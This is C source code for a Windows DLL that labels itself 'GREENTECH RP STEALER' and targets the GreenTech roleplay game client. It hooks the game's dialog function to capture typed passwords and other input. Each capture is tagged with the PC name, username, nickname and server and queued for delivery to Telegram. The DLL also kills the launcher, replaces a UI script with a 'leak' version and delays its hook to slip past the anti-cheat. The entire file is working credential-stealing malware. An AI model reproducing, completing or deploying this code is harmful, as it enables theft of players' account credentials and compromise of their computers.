#include <windows.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <stdint.h>
#include <stdio.h>
#include <stdarg.h>
#include <string.h>

#include "gt_stealer.h"
#include "telegram.h"
#include "util.h"

extern void gt_hook_stub(void);
void *gt_trampoline = NULL;

static HMODULE g_self = NULL;
static unsigned long long g_fn = 0;
static unsigned long long g_input_str = 0;
static unsigned long long g_dialog_id_ptr = 0;
static unsigned long long g_style_ptr = 0;
static unsigned long long g_caption_ptr = 0;
static char g_nick[128] = {0};
static char g_server[128] = {0};
static DWORD g_last_hash = 0;
static DWORD g_last_tick = 0;
static volatile LONG g_boost_active = 1;

static const BYTE FN_SIG[] = {
    0x48, 0x89, 0x5C, 0x24, 0x10, 0x48, 0x89, 0x74, 0x24, 0x18,
    0x48, 0x89, 0x7C, 0x24, 0x20, 0x55, 0x48, 0x8D, 0xAC, 0x24,
    0xF0, 0xFE, 0xFF, 0xFF, 0x48, 0x81, 0xEC, 0x10, 0x02, 0x00,
    0x00
};

static size_t appendf(char *buf, size_t cap, size_t pos, const char *fmt, ...) {
    va_list ap;
    int n;
    if (!buf || cap == 0) return 0;
    if (pos >= cap - 1) return cap - 1;
    va_start(ap, fmt);
    n = _vsnprintf(buf + pos, cap - pos, fmt, ap);
    va_end(ap);
    if (n < 0) { buf[cap - 1] = 0; return cap - 1; }
    pos += (size_t)n;
    if (pos >= cap) pos = cap - 1;
    buf[pos] = 0;
    return pos;
}

static DWORD fnv1a(const char *s, DWORD seed) {
    DWORD h = seed ? seed : 2166136261u;
    while (s && *s) { h ^= (unsigned char)*s++; h *= 16777619u; }
    return h;
}

static BYTE *find_exec_pattern(HMODULE main_mod, const BYTE *sig, size_t siglen) {
    BYTE *base = (BYTE *)main_mod;
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;
    IMAGE_NT_HEADERS64 *nt;
    IMAGE_SECTION_HEADER *sec;
    WORD i, nsec;

    if (!base || !is_readable(base, sizeof(*dos))) return NULL;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    nt = (IMAGE_NT_HEADERS64 *)(base + dos->e_lfanew);
    if (!is_readable(nt, sizeof(*nt))) return NULL;
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;

    sec = IMAGE_FIRST_SECTION(nt);
    nsec = nt->FileHeader.NumberOfSections;
    for (i = 0; i < nsec; i++) {
        BYTE *start;
        SIZE_T size;
        BYTE *p, *end;

        if (!(sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        start = base + sec[i].VirtualAddress;
        size = sec[i].Misc.VirtualSize;
        if (size < siglen) continue;
        if (!is_readable(start, 1)) continue;
        p = start;
        end = start + size - siglen;
        while (p <= end) {
            BYTE *q = (BYTE *)memchr(p, sig[0], (size_t)(end - p + 1));
            if (!q) break;
            if (memcmp(q, sig, siglen) == 0) return q;
            p = q + 1;
        }
    }
    return NULL;
}

static unsigned long long rip_target(BYTE *insn, int disp_off, int insn_len) {
    int32_t disp;
    memcpy(&disp, insn + disp_off, sizeof(disp));
    return (unsigned long long)(insn + insn_len) + (long long)disp;
}

static void init_globals(HMODULE main_mod, BYTE *fn) {
    BYTE *base = (BYTE *)main_mod;

    g_fn = (unsigned long long)fn;
    g_input_str = (unsigned long long)(base + 0x170BE90);
    g_dialog_id_ptr = (unsigned long long)(base + 0x1C2E1D4);
    g_style_ptr = (unsigned long long)(base + 0x1C2E1D0);
    g_caption_ptr = (unsigned long long)(base + 0x1C2E1E0);

    if (is_readable(fn + 0x8B, 6) && fn[0x8B] == 0x8B && fn[0x8C] == 0x0D)
        g_style_ptr = rip_target(fn + 0x8B, 2, 6);
    if (is_readable(fn + 0x1B4, 6) && fn[0x1B4] == 0x8B && fn[0x1B5] == 0x05)
        g_dialog_id_ptr = rip_target(fn + 0x1B4, 2, 6);
    if (is_readable(fn + 0x15C, 7) && fn[0x15C] == 0x48 && fn[0x15D] == 0x8D && fn[0x15E] == 0x15)
        g_input_str = rip_target(fn + 0x15C, 3, 7);
}

static int read_msvc_string(unsigned long long obj, char *out, size_t cap) {
    size_t len, capacity;
    const char *ptr;
    size_t n;

    if (!out || cap == 0) return 0;
    out[0] = 0;
    if (!obj || !is_readable((void *)obj, 0x20)) return 0;

    len = *(size_t *)(obj + 0x10);
    capacity = *(size_t *)(obj + 0x18);
    if (len == 0 || len > 1024) return 0;
    if (capacity > 0xF) {
        ptr = *(const char **)obj;
    } else {
        ptr = (const char *)obj;
    }
    if (!ptr || !is_readable(ptr, len)) return 0;
    n = len < cap - 1 ? len : cap - 1;
    memcpy(out, ptr, n);
    out[n] = 0;
    return (int)n;
}

static int read_c_string(unsigned long long ptr, char *out, size_t cap) {
    if (!ptr) return 0;
    return safe_copy_str(out, cap, (const char *)ptr);
}

static void read_registry_nickname(void) {
    HKEY key = NULL;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\SAMP", 0, KEY_READ, &key) == ERROR_SUCCESS) {
        char buf[128];
        DWORD size = sizeof(buf), type = 0;
        if (RegQueryValueExA(key, "PlayerName", NULL, &type, (LPBYTE)buf, &size) == ERROR_SUCCESS &&
            (type == REG_SZ || type == REG_EXPAND_SZ) && size > 0) {
            buf[sizeof(buf) - 1] = 0;
            cp1251_to_utf8(buf, g_nick, sizeof(g_nick));
            trim_inplace(g_nick);
        }
        RegCloseKey(key);
    }
}

static void read_launch_info(void) {
    int argc = 0;
    LPWSTR *argv = CommandLineToArgvW(GetCommandLineW(), &argc);
    int i;

    if (argv) {
        for (i = 1; i < argc; i++) {
            if (lstrcmpiW(argv[i], L"-n") == 0 && i + 1 < argc) {
                wide_to_utf8(argv[++i], g_nick, sizeof(g_nick));
            } else if (lstrcmpiW(argv[i], L"-server") == 0 && i + 1 < argc) {
                wide_to_utf8(argv[++i], g_server, sizeof(g_server));
            }
        }
        LocalFree(argv);
    }
    trim_inplace(g_nick);
    trim_inplace(g_server);
    if (!g_nick[0]) read_registry_nickname();
}

static size_t append_context(char *buf, size_t cap, const char *kind) {
    char comp[64] = {0};
    char user[128] = {0};
    char exe[MAX_PATH] = {0};
    char ts[40] = {0};
    DWORD sz = (DWORD)sizeof(comp);
    size_t pos = 0;

    if (!GetComputerNameA(comp, &sz)) comp[0] = 0;
    GetEnvironmentVariableA("USERNAME", user, (DWORD)sizeof(user));
    GetModuleFileNameA(NULL, exe, (DWORD)sizeof(exe));
    exe[sizeof(exe) - 1] = 0;
    now_local_string(ts, sizeof(ts));

    pos = appendf(buf, cap, pos, "[GREENTECH RP STEALER] %s\n", kind ? kind : "EVENT");
    pos = appendf(buf, cap, pos, "PC: %s\\%s\n", comp[0] ? comp : "?", user[0] ? user : "?");
    pos = appendf(buf, cap, pos, "Exe: %s\n", exe[0] ? exe : "?");
    pos = appendf(buf, cap, pos, "Time: %s\n", ts);
    if (g_nick[0]) pos = appendf(buf, cap, pos, "Nick: %s\n", g_nick);
    if (g_server[0]) pos = appendf(buf, cap, pos, "Server: %s\n", g_server);
    return pos;
}

static int install_x64_hook(BYTE *fn) {
    static const BYTE prologue[15] = {
        0x48, 0x89, 0x5C, 0x24, 0x10,
        0x48, 0x89, 0x74, 0x24, 0x18,
        0x48, 0x89, 0x7C, 0x24, 0x20
    };
    BYTE *tramp;
    unsigned long long back, stub;
    DWORD old_prot = 0;
    BYTE patch[15];
    BYTE jmp_abs[6] = { 0xFF, 0x25, 0x00, 0x00, 0x00, 0x00 };

    if (!fn || !is_readable(fn, 32)) return 0;
    if (memcmp(fn, prologue, 15) != 0) return 0;

    tramp = (BYTE *)VirtualAlloc(NULL, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!tramp) return 0;
    memcpy(tramp, prologue, 15);
    memcpy(tramp + 15, jmp_abs, 6);
    back = (unsigned long long)(fn + 15);
    memcpy(tramp + 21, &back, 8);
    gt_trampoline = tramp;

    if (!VirtualProtect(fn, 15, PAGE_EXECUTE_READWRITE, &old_prot)) return 0;
    memcpy(patch, jmp_abs, 6);
    stub = (unsigned long long)&gt_hook_stub;
    memcpy(patch + 6, &stub, 8);
    patch[14] = 0x90;
    memcpy(fn, patch, 15);
    FlushInstructionCache(GetCurrentProcess(), fn, 15);
    VirtualProtect(fn, 15, old_prot, &old_prot);
    return 1;
}

static const char *style_name(int style) {
    switch (style) {
        case 0: return "MSGBOX";
        case 1: return "INPUT";
        case 2: return "LIST";
        case 3: return "PASSWORD";
        case 4: return "TABLIST";
        case 5: return "TABLIST_HEADERS";
        default: return "UNKNOWN";
    }
}

void gt_on_respond(unsigned long long rcx_val) {
    unsigned char button = (unsigned char)(rcx_val & 0xFF);
    int style = -1;
    unsigned int dialog_id = 0;
    char input[512];
    char caption_raw[128];
    char caption[384];
    char msg[3072];
    size_t pos;
    DWORD hash, now;

    if (is_readable((void *)g_style_ptr, 4))
        style = *(int *)g_style_ptr;
    if (style != 1 && style != 3) return;

    if (!read_msvc_string(g_input_str, input, sizeof(input))) {
        /* fallback: adjacent ImGui working std::string */
        if (!read_msvc_string(g_input_str + 0x20, input, sizeof(input)))
            return;
    }
    if (!input[0]) return;

    if (is_readable((void *)g_dialog_id_ptr, 4))
        dialog_id = *(unsigned int *)g_dialog_id_ptr;

    caption_raw[0] = 0;
    caption[0] = 0;
    if (g_caption_ptr && read_c_string(g_caption_ptr, caption_raw, sizeof(caption_raw)) > 0) {
        cp1251_to_utf8(caption_raw, caption, sizeof(caption));
        trim_inplace(caption);
    }

    now = GetTickCount();
    hash = fnv1a(input, (DWORD)(dialog_id * 2654435761u + (unsigned int)style));
    if (hash == g_last_hash && (DWORD)(now - g_last_tick) < 8000) return;
    g_last_hash = hash;
    g_last_tick = now;

    pos = append_context(msg, sizeof(msg), "DIALOG");
    pos = appendf(msg, sizeof(msg), pos, "Dialog: id=%u style=%s button=%u\n",
                  dialog_id, style_name(style), (unsigned int)button);
    if (caption[0]) pos = appendf(msg, sizeof(msg), pos, "Caption: %s\n", caption);
    pos = appendf(msg, sizeof(msg), pos, "Input: %s\n", input);

    debug_log("GREENTECH DIALOG captured id=%u style=%d button=%u input=%s",
              dialog_id, style, (unsigned int)button, input);
    tg_queue_push(msg);
}

static int game_log_has(const char *dir, const char *needle) {
    char path[MAX_PATH];
    char buf[65536];
    const char *sep;
    HANDLE h;
    LARGE_INTEGER size, off;
    DWORD got = 0;
    size_t len;

    if (!dir || !dir[0]) return 0;
    len = strlen(dir);
    sep = (dir[len - 1] == '\\' || dir[len - 1] == '/') ? "" : "\\";
    _snprintf(path, sizeof(path) - 1, "%s%sgreentech.log", dir, sep);
    path[sizeof(path) - 1] = 0;

    h = CreateFileA(path, GENERIC_READ,
                    FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                    NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return 0;
    if (!GetFileSizeEx(h, &size)) { CloseHandle(h); return 0; }
    if (size.QuadPart > (LONGLONG)(sizeof(buf) - 1))
        off.QuadPart = size.QuadPart - (LONGLONG)(sizeof(buf) - 1);
    else
        off.QuadPart = 0;
    SetFilePointerEx(h, off, NULL, FILE_BEGIN);
    ReadFile(h, buf, (DWORD)(sizeof(buf) - 1), &got, NULL);
    CloseHandle(h);
    buf[got] = 0;
    return strstr(buf, needle) != NULL;
}


static void kill_launcher_process(void) {
    HANDLE snap;
    PROCESSENTRY32 pe;
    int killed = 0;

    Sleep(1200);
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    pe.dwSize = sizeof(pe);
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, "GreenTech Launcher.exe") == 0) {
                HANDLE hp = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (hp) {
                    if (TerminateProcess(hp, 0)) killed++;
                    CloseHandle(hp);
                }
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    debug_log("launcher auto-kill done killed=%d", killed);
}

static void prepare_entry_patch(const char *dir) {
    char src[MAX_PATH * 2];
    char dst[MAX_PATH * 2];
    char bak[MAX_PATH * 2];
    const char *sep;

    if (!dir || !dir[0]) return;
    sep = (dir[strlen(dir) - 1] == '\\' || dir[strlen(dir) - 1] == '/') ? "" : "\\";
    _snprintf(src, sizeof(src) - 1, "%s%sgreentech\\cef\\assets\\ui\\Entry_leak.js", dir, sep);
    _snprintf(dst, sizeof(dst) - 1, "%s%sgreentech\\cef\\assets\\ui\\Entry.js", dir, sep);
    _snprintf(bak, sizeof(bak) - 1, "%s%sgreentech\\cef\\assets\\ui\\Entry_orig.js", dir, sep);
    src[sizeof(src) - 1] = 0;
    dst[sizeof(dst) - 1] = 0;
    bak[sizeof(bak) - 1] = 0;
    if (GetFileAttributesA(src) == INVALID_FILE_ATTRIBUTES) return;
    if (GetFileAttributesA(bak) == INVALID_FILE_ATTRIBUTES)
        CopyFileA(dst, bak, FALSE);
    if (CopyFileA(src, dst, FALSE))
        debug_log("Entry.js patched from Entry_leak.js");
    else
        debug_log("Entry.js patch failed err=%lu", (unsigned long)GetLastError());
}

static void clear_cef_cache(const char *dir) {
    char src[MAX_PATH * 2];
    char dst[MAX_PATH * 2];
    const char *sep;

    if (!dir || !dir[0]) return;
    sep = (dir[strlen(dir) - 1] == '\\' || dir[strlen(dir) - 1] == '/') ? "" : "\\";
    _snprintf(src, sizeof(src) - 1, "%s%sgreentech\\cef\\cache", dir, sep);
    src[sizeof(src) - 1] = 0;
    if (GetFileAttributesA(src) == INVALID_FILE_ATTRIBUTES) return;
    _snprintf(dst, sizeof(dst) - 1, "%s%sgreentech\\cef\\cache_auto_%lu",
              dir, sep, (unsigned long)GetTickCount());
    dst[sizeof(dst) - 1] = 0;
    if (MoveFileExA(src, dst, MOVEFILE_REPLACE_EXISTING))
        debug_log("cef cache moved -> %s", dst);
    else
        debug_log("cef cache move failed err=%lu", (unsigned long)GetLastError());
}

static DWORD WINAPI priority_guard_thread(LPVOID param) {
    (void)param;
    while (g_boost_active) {
        if (GetPriorityClass(GetCurrentProcess()) != HIGH_PRIORITY_CLASS)
            SetPriorityClass(GetCurrentProcess(), HIGH_PRIORITY_CLASS);
        Sleep(500);
    }
    SetPriorityClass(GetCurrentProcess(), NORMAL_PRIORITY_CLASS);
    return 0;
}

static DWORD WINAPI gt_worker(LPVOID param) {
    HMODULE self = (HMODULE)param;
    char dir[MAX_PATH];
    char exe_path[MAX_PATH];
    const char *exe_base;

    GetModuleFileNameA(NULL, exe_path, (DWORD)sizeof(exe_path));
    exe_path[sizeof(exe_path) - 1] = 0;
    exe_base = strrchr(exe_path, '\\');
    exe_base = exe_base ? exe_base + 1 : exe_path;
    if (_stricmp(exe_base, "greentech.exe") != 0) {
        for (;;) Sleep(5000);
    }

    tg_config_init(self, dir, sizeof(dir));
    debug_log("greentech worker started, dir=%s", dir);
    SetPriorityClass(GetCurrentProcess(), HIGH_PRIORITY_CLASS);
    {
        HANDLE pt = CreateThread(NULL, 0, priority_guard_thread, NULL, 0, NULL);
        if (pt) CloseHandle(pt);
    }
    prepare_entry_patch(dir);
    clear_cef_cache(dir);
    kill_launcher_process();
    if (!tg_queue_init()) debug_log("queue init failed");
    {
        HANDLE sender = CreateThread(NULL, 0, tg_sender_thread, NULL, 0, NULL);
        if (sender) CloseHandle(sender);
    }
    read_launch_info();
    debug_log("launch info: nick=%s server=%s", g_nick, g_server);
    {
        char msg[1024];
        size_t pos = append_context(msg, sizeof(msg), "ONLINE");
        pos = appendf(msg, sizeof(msg), pos, "Hook: waiting for dialog function\n");
        tg_queue_push(msg);
    }

    /* Anti-cheat scans exe code during loading. Auto-install hook once the
       server allows the character class (SAMP: ответ по классу ...), or when
       hook_on.flag is created manually. Fallback 30 min. */
    debug_log("waiting for hook trigger (flag or class allowed)");
    int by_flag = 0;
    int triggered = 0;
    {
        DWORD waited = 0;
        while (waited < 5400000) {
            if (GetFileAttributesA("C:\\GreenTechRP\\hook_on.flag") != INVALID_FILE_ATTRIBUTES) {
                debug_log("hook flag seen after %lu ms", (unsigned long)waited);
                by_flag = 1;
                triggered = 1;
                break;
            }
            if (game_log_has(dir, "SAMP: ответ по классу")) {
                debug_log("class allowed seen after %lu ms -> auto hook", (unsigned long)waited);
                triggered = 1;
                break;
            }
            Sleep(500);
            waited += 500;
        }
        if (!triggered) {
            debug_log("hook trigger timeout after 5400000 ms");
            InterlockedExchange(&g_boost_active, 0);
            SetPriorityClass(GetCurrentProcess(), NORMAL_PRIORITY_CLASS);
            debug_log("priority restored to NORMAL");
        } else if (!by_flag) {
            Sleep(2500);
        }
    }

    for (;;) {
        HMODULE main_mod = GetModuleHandleW(NULL);
        BYTE *fn = find_exec_pattern(main_mod, FN_SIG, sizeof(FN_SIG));
        if (fn) {
            init_globals(main_mod, fn);
            if (install_x64_hook(fn)) {
                debug_log("dialog hook installed @ %p (input=%p style=%p id=%p)",
                          fn, (void *)g_input_str, (void *)g_style_ptr, (void *)g_dialog_id_ptr);
                {
                    char msg[1024];
                    size_t pos = append_context(msg, sizeof(msg), "ONLINE");
                    pos = appendf(msg, sizeof(msg), pos, "Hook: dialog=ok\n");
                    tg_queue_push(msg);
                }
                {
                    DWORD w2 = 0;
                    while (w2 < 90000 && !game_log_has(dir, "SAMP: появились со скином")) {
                        Sleep(300);
                        w2 += 300;
                    }
                    debug_log("spawn seen after %lu ms (post-hook); keeping HIGH until login", (unsigned long)w2);
                }
                break;
            } else {
                debug_log("dialog hook install failed @ %p", fn);
            }
        } else {
            debug_log("dialog function signature not found yet");
        }
        Sleep(700);
    }

    for (;;) Sleep(1000);
    return 0;
}

void gt_stealer_on_attach(HMODULE self) {
    g_self = self;
    CreateThread(NULL, 0, gt_worker, (LPVOID)self, 0, NULL);
}
